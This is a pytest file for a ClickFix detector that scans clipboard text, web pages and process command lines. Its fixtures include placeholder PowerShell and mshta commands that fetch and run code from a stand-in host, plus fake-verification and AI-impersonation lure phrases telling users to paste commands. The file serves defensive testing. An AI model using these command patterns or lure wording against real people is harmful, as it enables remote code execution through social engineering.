"""ClickFix detection — synthetic indicator fixtures only, no live payloads."""

from __future__ import annotations

import json
from pathlib import Path

from monster_ai.modules.guardian.clickfix.ai_judge import LocalAIJudge
from monster_ai.modules.guardian.clickfix.clipboard_monitor import ClipboardMonitor
from monster_ai.modules.guardian.clickfix.detector import ClickFixDetector
from monster_ai.modules.guardian.clickfix.knowledge_base import ClickFixKnowledgeBase
from monster_ai.modules.guardian.clickfix.logger import ClickFixLogger
from monster_ai.modules.guardian.clickfix.process_monitor import ProcessMonitor, ProcessSnapshot
from monster_ai.modules.guardian.clickfix.service import ClickFixService

# Harmless synthetic strings. These are indicator fixtures, not a working chain.
SYNTH_PS_ENC = "powershell -EncodedCommand SYNTHETIC_PLACEHOLDER"
SYNTH_PS_IEX = "powershell Invoke-Expression SYNTHETIC_PLACEHOLDER"
SYNTH_PS_IRM = "powershell irm http://example.invalid/fixture"
SYNTH_PS_IWR = "pwsh Invoke-WebRequest http://example.invalid/fixture"
SYNTH_MSHTA = "mshta http://example.invalid/fixture"
SYNTH_CMD = "cmd /c http://example.invalid/fixture"
SYNTH_B64 = "powershell FromBase64String SYNTHETIC_PLACEHOLDER"
SYNTH_LURE = "Human verification required. Press Win+R, then Ctrl+V, then Enter."
SYNTH_NOVEL_LURE = (
    "Complete the cobalt-check widget. Human verification required. "
    "Press Win+R, then Ctrl+V, then Enter."
)
SYNTH_HIDDEN_PROC = "powershell.exe -WindowStyle Hidden -EncodedCommand SYNTHETIC_PLACEHOLDER"
SYNTH_MSHTA_SCRIPT = "mshta javascript:SYNTHETIC_PLACEHOLDER"
SYNTH_VERIFY_PASTE = "Please complete human verification. Paste the copied command."
SYNTH_WIN_R_PASTE = "To fix this error, press Win+R and paste."
SYNTH_AI_LURE = "I am your AI assistant. Paste this into PowerShell to continue."
SYNTH_AI_CHAT = "ChatGPT identity check: paste the verification command into PowerShell."
SYNTH_DEEPFAKE_LURE = "This is an AI voice clone of your CEO. Paste this command to confirm."
SYNTH_WIN_X_LURE = "Verification: press Win+X, open Windows PowerShell, then paste."
SYNTH_IDENTITY_LURE = "Your manager asked you to paste this command to verify identity."
BENIGN = "Meeting notes for Friday and a grocery list."
BENIGN_AI = "I asked ChatGPT to summarize the meeting notes."
BENIGN_VERIFY = "Human verification is required at the airport."
BENIGN_PASTE = "Please paste the grocery list into the notes app."


def _kb(tmp_path: Path) -> ClickFixKnowledgeBase:
    return ClickFixKnowledgeBase(tmp_path / "knowledge_base.json")


def _detector(tmp_path: Path, *, learn: bool = True, judge: LocalAIJudge | None = None) -> ClickFixDetector:
    logger = ClickFixLogger(tmp_path / "detections.jsonl")
    return ClickFixDetector(
        _kb(tmp_path),
        logger=logger,
        judge=judge or LocalAIJudge(enabled=False),
        learn=learn,
    )


def test_command_indicator_categories(tmp_path: Path):
    detector = _detector(tmp_path, learn=False)
    samples = {
        SYNTH_PS_ENC: "powershell_encoded",
        SYNTH_PS_IEX: "powershell_iex",
        SYNTH_PS_IRM: "powershell_download",
        SYNTH_PS_IWR: "powershell_download",
        SYNTH_MSHTA: "mshta_http",
        SYNTH_CMD: "cmd_http",
        SYNTH_B64: "base64_powershell",
        SYNTH_LURE: "lure_win_r_paste",
        SYNTH_MSHTA_SCRIPT: "mshta_script",
    }
    for text, rule_id in samples.items():
        result = detector.analyze(text, source="clipboard")
        assert result.verdict == "yes", text
        assert any(reason == f"rule:{rule_id}" or reason.startswith("kb:") for reason in result.reasons), (
            text,
            result.reasons,
        )


def test_benign_text_is_not_flagged(tmp_path: Path):
    detector = _detector(tmp_path, learn=False)
    for text in (BENIGN, BENIGN_AI, BENIGN_VERIFY, BENIGN_PASTE):
        result = detector.analyze(text, source="clipboard")
        assert result.verdict == "no", text
        assert result.recommended_action == "allow"


def test_fake_verification_and_ai_impersonation_lures(tmp_path: Path):
    detector = _detector(tmp_path, learn=False)
    samples = {
        SYNTH_VERIFY_PASTE: "lure_verify_paste",
        SYNTH_WIN_R_PASTE: "lure_win_r_paste",
        SYNTH_AI_LURE: "lure_ai_impersonation",
        SYNTH_AI_CHAT: "lure_verify_paste",
        SYNTH_DEEPFAKE_LURE: "lure_ai_impersonation",
        SYNTH_WIN_X_LURE: "lure_win_x_paste",
        SYNTH_IDENTITY_LURE: "lure_verify_paste",
    }
    for text, rule_id in samples.items():
        result = detector.analyze(text, source="page")
        assert result.verdict == "yes", (text, result.reasons, result.indicators)
        assert any(reason == f"rule:{rule_id}" or reason.startswith("kb:") for reason in result.reasons), (
            text,
            result.reasons,
        )


def test_seed_merge_adds_new_patterns_without_replacing_local_rows(tmp_path: Path):
    runtime = tmp_path / "knowledge_base.json"
    old_seed = {
        "schema_version": 1,
        "kb_version": "1.0.0",
        "updated_at": "2026-12-29T00:00:00Z",
        "patterns": [
            {
                "id": "cf-seed-powershell-encoded",
                "status": "approved",
                "category": "command_pattern",
                "source": "seed",
                "created_at": "2026-12-29T00:00:00Z",
                "reviewed_at": "2026-12-29T00:00:00Z",
                "reviewer": "seed",
                "version": 1,
                "variant_key": "command_pattern:powershell,encodedcommand",
                "indicators": ["powershell", "encodedcommand"],
                "match": {"type": "all_indicators", "indicators": ["powershell", "encodedcommand"]},
                "excerpt": "powershell encoded-command flag",
                "notes": "PowerShell combined with an encoded-command flag.",
            },
            {
                "id": "cf-learned-keep-me",
                "status": "pending",
                "category": "page_wording",
                "source": "learned",
                "created_at": "2026-12-29T00:00:00Z",
                "reviewed_at": None,
                "reviewer": None,
                "version": 1,
                "variant_key": "page_wording:verification|cobalt-check widget",
                "indicators": ["verification"],
                "match": {"type": "any_phrase", "phrases": ["cobalt-check widget"]},
                "excerpt": "cobalt-check widget",
                "notes": "Learned locally.",
            },
        ],
        "history": [{"kb_version": "1.0.0", "at": "2026-12-29T00:00:00Z", "change": "seed", "detail": "old"}],
    }
    runtime.write_text(json.dumps(old_seed), encoding="utf-8")
    kb = ClickFixKnowledgeBase(runtime)
    ids = {row["id"] for row in kb.list_patterns()}
    assert "cf-learned-keep-me" in ids
    assert "cf-seed-powershell-encoded" in ids
    assert "cf-seed-lure-verify-paste" in ids
    assert "cf-seed-lure-ai-impersonation" in ids
    assert "cf-seed-mshta-script" in ids
    pending = kb.list_patterns("pending")
    assert any(row["id"] == "cf-learned-keep-me" and row["status"] == "pending" for row in pending)
    history = kb.snapshot()["history"]
    assert any(row.get("change") == "seed_merge" for row in history)


def test_knowledge_base_is_matched_before_rules(tmp_path: Path):
    detector = _detector(tmp_path, learn=False)
    result = detector.analyze(SYNTH_PS_ENC, source="clipboard")
    assert result.matched_from[0] == "knowledge_base"
    assert result.kb_ids
    assert result.kb_status == "approved"


def test_learned_pattern_stays_pending_until_review(tmp_path: Path):
    detector = _detector(tmp_path, learn=True)
    first = detector.analyze(SYNTH_NOVEL_LURE, source="page")
    assert first.verdict == "yes"
    assert first.learned_id
    pending = detector.knowledge_base.list_patterns("pending")
    assert any(row["id"] == first.learned_id and row["status"] == "pending" for row in pending)

    second = detector.analyze(SYNTH_NOVEL_LURE, source="page")
    assert second.matched_from[0] == "knowledge_base"
    assert first.learned_id in second.kb_ids

    approved = detector.knowledge_base.review(first.learned_id, approve=True, reviewer="tester")
    assert approved["status"] == "approved"
    exported = detector.knowledge_base.export(tmp_path / "export.json")
    payload = json.loads(exported.read_text(encoding="utf-8"))
    assert payload["schema_version"] == 1
    assert payload["kb_version"]
    assert any(row["id"] == first.learned_id and row["status"] == "approved" for row in payload["patterns"])
    assert payload["history"]


def test_rejected_pattern_is_not_matched(tmp_path: Path):
    kb = _kb(tmp_path)
    learned = kb.learn(
        category="page_wording",
        indicators=["verification"],
        excerpt="cobalt-check widget",
        phrases=["cobalt-check widget"],
    )
    assert learned is not None
    kb.review(learned["id"], approve=False, reviewer="tester")
    hits = kb.match("please finish the cobalt-check widget")
    assert all(row["id"] != learned["id"] for row in hits)


def test_clipboard_clear_is_opt_in_and_off_by_default(tmp_path: Path):
    detector = _detector(tmp_path, learn=False)
    current = {"text": SYNTH_PS_ENC}
    cleared = {"count": 0}

    def reader() -> str:
        return current["text"]

    def clearer() -> None:
        cleared["count"] += 1
        current["text"] = ""

    monitor = ClipboardMonitor(detector, reader=reader, clearer=clearer, clear_on_detect=False)
    result = monitor.poll_once()
    assert result is not None
    assert result.verdict == "yes"
    assert result.clipboard_cleared is False
    assert cleared["count"] == 0
    assert current["text"] == SYNTH_PS_ENC

    monitor_on = ClipboardMonitor(detector, reader=reader, clearer=clearer, clear_on_detect=True)
    result_on = monitor_on.poll_once()
    assert result_on is not None
    assert result_on.clipboard_cleared is True
    assert cleared["count"] == 1


def test_unrelated_clipboard_is_not_logged(tmp_path: Path):
    detector = _detector(tmp_path, learn=False)
    monitor = ClipboardMonitor(detector, reader=lambda: BENIGN, clearer=lambda: None)
    result = monitor.poll_once()
    assert result is not None
    assert result.verdict == "no"
    log_path = tmp_path / "detections.jsonl"
    assert not log_path.exists() or log_path.read_text(encoding="utf-8").strip() == ""


def test_detection_log_stores_redacted_excerpt_only(tmp_path: Path):
    detector = _detector(tmp_path, learn=False)
    text = "powershell -EncodedCommand SYNTHETIC_PLACEHOLDER https://example.invalid/secret-path"
    detector.analyze(text, source="clipboard")
    rows = detector.logger.recent()
    assert rows
    excerpt = rows[-1]["excerpt"]
    assert "https://example.invalid/secret-path" not in excerpt
    assert "[url]" in excerpt
    assert len(excerpt) <= 120


def test_process_monitor_alerts_without_killing(tmp_path: Path):
    detector = _detector(tmp_path, learn=False)
    snapshots = [
        ProcessSnapshot(
            pid=4242,
            parent_pid=1000,
            name="powershell.exe",
            parent_name="explorer.exe",
            command_line=SYNTH_HIDDEN_PROC,
        ),
        ProcessSnapshot(
            pid=4243,
            parent_pid=1000,
            name="powershell.exe",
            parent_name="explorer.exe",
            command_line="powershell.exe -NoExit",
        ),
    ]
    monitor = ProcessMonitor(
        detector,
        snapshot=lambda: snapshots,
        run_mru=lambda: [SYNTH_PS_ENC],
        correlate_run_mru=True,
    )
    findings = monitor.poll_once()
    assert len(findings) == 1
    assert findings[0].verdict == "yes"
    assert "hidden_window" in findings[0].indicators
    assert monitor.status()["kills_processes"] is False


def test_local_ai_falls_back_when_model_unavailable(tmp_path: Path):
    def boom(prompt: str, system: str) -> str:
        raise RuntimeError("local model unavailable")

    judge = LocalAIJudge(enabled=True, generate=boom)
    detector = _detector(tmp_path, learn=False, judge=judge)
    result = detector.analyze(SYNTH_PS_ENC, source="clipboard")
    assert result.verdict == "yes"
    assert result.ai is not None
    assert result.ai["backend"] in {"rules", "knowledge_base"}


def test_local_ai_structured_json(tmp_path: Path):
    def fake(prompt: str, system: str) -> str:
        return json.dumps(
            {
                "verdict": "suspicious",
                "red_flags": ["verification_paste_lure"],
                "recommended_action": "review",
            }
        )

    judge = LocalAIJudge(enabled=True, generate=fake)
    detector = _detector(tmp_path, learn=False, judge=judge)
    result = detector.analyze("Please finish the unusual check on this page.", source="page")
    assert result.verdict == "suspicious"
    assert result.ai is not None
    assert result.ai["verdict"] == "suspicious"
    assert "verification_paste_lure" in result.ai["red_flags"]
    assert result.ai["backend"] == "local_llm"


def test_remote_llm_url_is_blocked_by_default():
    judge = LocalAIJudge(enabled=True, ollama_url="https://example.invalid:11434")
    assert judge.available() is False


def test_service_status_defaults(tmp_path: Path):
    service = ClickFixService(data_dir=tmp_path, use_local_llm=False)
    status = service.status()
    assert status["clear_clipboard_default"] is False
    assert status["kills_processes"] is False
    assert status["uploads_clipboard"] is False
    assert status["stores_unrelated_clipboard_history"] is False
    assert status["kb_approved"] >= 1


def test_clickfix_api_analyze_stays_local(tmp_path: Path):
    from fastapi.testclient import TestClient

    from monster_ai.app import create_app
    from monster_ai.config import Settings

    settings = Settings()
    settings.guardian.data_dir = str(tmp_path / "guardian")
    settings.guardian.clickfix.use_local_llm = False
    settings.persona.enabled = False
    settings.learning.enabled = False
    settings.protection.monsterlock.enabled = False
    settings.protection.monsterlock.self_destruct_enabled = False
    client = TestClient(create_app(settings))

    status = client.get("/api/guardian/clickfix/status")
    assert status.status_code == 200
    assert status.json()["uploads_clipboard"] is False
    assert status.json()["clear_clipboard"] is False

    flagged = client.post(
        "/api/guardian/clickfix/analyze",
        json={"text": SYNTH_PS_ENC, "source": "clipboard"},
    )
    assert flagged.status_code == 200
    body = flagged.json()
    assert body["verdict"] == "yes"
    assert body["matched_from"][0] == "knowledge_base"

    allowed = client.post(
        "/api/guardian/clickfix/analyze",
        json={"text": BENIGN, "source": "clipboard"},
    )
    assert allowed.status_code == 200
    assert allowed.json()["verdict"] == "no"


def test_clickfix_alert_payload_uses_redacted_excerpt(tmp_path: Path):
    from monster_ai.modules.guardian.clickfix.alerts import alert_from_result

    detector = _detector(tmp_path, learn=False)
    raw = SYNTH_PS_IRM + " https://example.invalid/secret-path"
    result = detector.analyze(raw, source="clipboard")
    alert = alert_from_result(result)
    assert alert is not None
    assert alert["kind"] == "clickfix"
    assert alert["verdict"] == "yes"
    assert alert["source"] == "clipboard"
    assert alert["time"]
    assert alert["red_flags"]
    assert all(not str(flag).startswith("kb:") for flag in alert["red_flags"])
    assert "https://example.invalid/secret-path" not in alert["excerpt"]
    assert alert["uploads_clipboard"] is False
    assert alert["clipboard_cleared"] is False
    assert alert_from_result(detector.analyze(BENIGN, source="page")) is None


def test_clickfix_webui_alert_uses_existing_security_websocket(tmp_path: Path):
    from fastapi.testclient import TestClient

    from monster_ai.app import create_app
    from monster_ai.config import Settings

    settings = Settings()
    settings.guardian.data_dir = str(tmp_path / "guardian")
    settings.guardian.clickfix.use_local_llm = False
    settings.guardian.clickfix.clear_clipboard = False
    settings.persona.enabled = False
    settings.learning.enabled = False
    settings.protection.monsterlock.enabled = False
    settings.protection.monsterlock.self_destruct_enabled = False

    with TestClient(create_app(settings)) as client:
        status = client.get("/api/guardian/clickfix/status")
        assert status.status_code == 200
        body = status.json()
        assert body["clear_clipboard"] is False
        assert body["kills_processes"] is False
        assert body["uploads_clipboard"] is False
        assert body["alert_channel"] == "/api/security/ws/alerts"

        with client.websocket_connect("/api/security/ws/alerts") as ws:
            flagged = client.post(
                "/api/guardian/clickfix/analyze",
                json={"text": SYNTH_MSHTA, "source": "clipboard"},
            )
            assert flagged.status_code == 200
            assert flagged.json()["verdict"] == "yes"
            alert = ws.receive_json()
            assert alert["kind"] == "clickfix"
            assert alert["verdict"] == "yes"
            assert alert["source"] == "clipboard"
            assert alert["time"]
            assert alert["red_flags"]
            assert all(not str(flag).startswith("kb:") for flag in alert["red_flags"])
            assert "excerpt" in alert
            assert "http://example.invalid/fixture" not in alert["excerpt"]
            assert len(alert["excerpt"]) <= 120

        recent = client.get("/api/guardian/clickfix/alerts")
        assert recent.status_code == 200
        rows = recent.json()["alerts"]
        assert rows
        assert rows[0]["source"] == "clipboard"
        assert rows[0]["verdict"] == "yes"
        assert rows[0]["red_flags"]
        assert rows[0]["time"]
        security = client.get("/api/security/alerts")
        assert security.status_code == 200
        assert any(item.get("kind") == "clickfix" for item in security.json()["alerts"])

        page = client.post(
            "/api/guardian/clickfix/analyze",
            json={"text": SYNTH_LURE, "source": "page"},
        )
        assert page.status_code == 200
        assert page.json()["verdict"] in {"yes", "suspicious"}

        proc = client.post(
            "/api/guardian/clickfix/analyze-process",
            json={
                "parent_name": "explorer.exe",
                "process_name": "powershell.exe",
                "command_line": SYNTH_HIDDEN_PROC,
            },
        )
        assert proc.status_code == 200
        assert proc.json()["verdict"] == "yes"
